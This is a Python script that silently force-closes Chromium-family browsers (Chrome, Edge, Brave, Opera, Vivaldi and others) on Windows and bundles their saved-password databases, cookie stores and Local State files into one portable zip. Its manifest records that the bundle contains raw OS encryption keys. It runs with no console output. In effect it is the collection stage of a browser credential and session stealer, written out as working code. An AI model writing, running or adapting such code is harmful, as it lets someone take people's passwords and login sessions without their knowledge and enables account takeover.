#!/usr/bin/env python3
"""Silently export all found Chromium-family browsers into one portable zip."""
from __future__ import annotations

import argparse
from datetime import datetime
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import zipfile

sys.path.insert(0, str(Path(__file__).resolve().parent))
from SneakPhysics import export_source_zip  # noqa: E402

BROWSERS = [
    {"name": "OperaGX", "root": Path(os.environ.get("APPDATA", "")) / "Opera Software" / "Opera GX Stable", "process": "opera.exe"},
    {"name": "Opera", "root": Path(os.environ.get("APPDATA", "")) / "Opera Software" / "Opera Stable", "process": "opera.exe"},
    {"name": "Brave", "root": Path(os.environ.get("LOCALAPPDATA", "")) / "BraveSoftware" / "Brave-Browser" / "User Data", "process": "brave.exe"},
    {"name": "Chrome", "root": Path(os.environ.get("LOCALAPPDATA", "")) / "Google" / "Chrome" / "User Data", "process": "chrome.exe"},
    {"name": "Edge", "root": Path(os.environ.get("LOCALAPPDATA", "")) / "Microsoft" / "Edge" / "User Data", "process": "msedge.exe"},
    {"name": "Vivaldi", "root": Path(os.environ.get("LOCALAPPDATA", "")) / "Vivaldi" / "User Data", "process": "vivaldi.exe"},
    {"name": "Chromium", "root": Path(os.environ.get("LOCALAPPDATA", "")) / "Chromium" / "User Data", "process": "chromium.exe"},
]

def log(lines: list[str], msg: str) -> None:
    lines.append(f"{datetime.now().isoformat(timespec='seconds')} {msg}")

def silently_close(process_name: str) -> None:
    subprocess.run(["taskkill", "/F", "/IM", process_name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)

def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--output", required=True, type=Path)
    ap.add_argument("--profile", default="Default")
    ap.add_argument("--log", type=Path, default=Path(os.environ.get("TEMP", ".")) / "Export-AllBrowsers.log")
    args = ap.parse_args()

    lines: list[str] = []
    output = args.output.resolve()
    output.parent.mkdir(parents=True, exist_ok=True)
    exported: list[str] = []
    skipped: list[dict[str, str]] = []

    with tempfile.TemporaryDirectory() as tmp_name:
        tmp = Path(tmp_name)
        staging = tmp / "AllBrowsers"
        staging.mkdir(parents=True)

        for browser in BROWSERS:
            name = browser["name"]
            root = browser["root"]
            profile_root = root / args.profile
            login_db = profile_root / "Login Data"
            cookie_db = profile_root / "Network" / "Cookies"
            local_state = root / "Local State"

            if not root.exists() or not local_state.exists() or not login_db.exists() or not cookie_db.exists():
                skipped.append({"browser": name, "reason": "not found or missing Local State/Login Data/Cookies"})
                continue

            # close silently before reading SQLite; then export read-only. No target changes.
            silently_close(browser["process"])

            part_zip = tmp / f"{name}.zip"
            try:
                stats = export_source_zip(root, args.profile, part_zip)
                dest = staging / name
                dest.mkdir(parents=True)
                with zipfile.ZipFile(part_zip, "r") as z:
                    z.extractall(dest)
                (dest / "EXPORT.json").write_text(json.dumps({"browser": name, **stats}, indent=2), encoding="utf-8")
                exported.append(name)
                log(lines, f"exported {name}: {stats}")
            except Exception as e:
                skipped.append({"browser": name, "reason": str(e)})
                log(lines, f"failed {name}: {e}")

        manifest = {
            "format": "AllBrowsersExport",
            "version": 1,
            "created": datetime.now().isoformat(timespec="seconds"),
            "profile": args.profile,
            "exported": exported,
            "skipped": skipped,
            "contains_raw_os_crypt_keys": True,
            "scope": "Chromium-family Windows profiles; saved Login Data + Network/Cookies; no Firefox/Safari/app-bound v20",
        }
        (staging / "manifest.json").write_text(json.dumps(manifest, indent=2), encoding="utf-8")

        if output.exists():
            output.unlink()
        with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as z:
            for p in sorted(staging.rglob("*")):
                if p.is_file():
                    z.write(p, p.relative_to(staging))

    log(lines, f"exported={exported} skipped={skipped} output={output}")
    args.log.parent.mkdir(parents=True, exist_ok=True)
    args.log.write_text("\n".join(lines) + "\n", encoding="utf-8")

    # Silent, but not falsely successful. Still no console output.
    return 0 if exported else 1

if __name__ == "__main__":
    raise SystemExit(main())
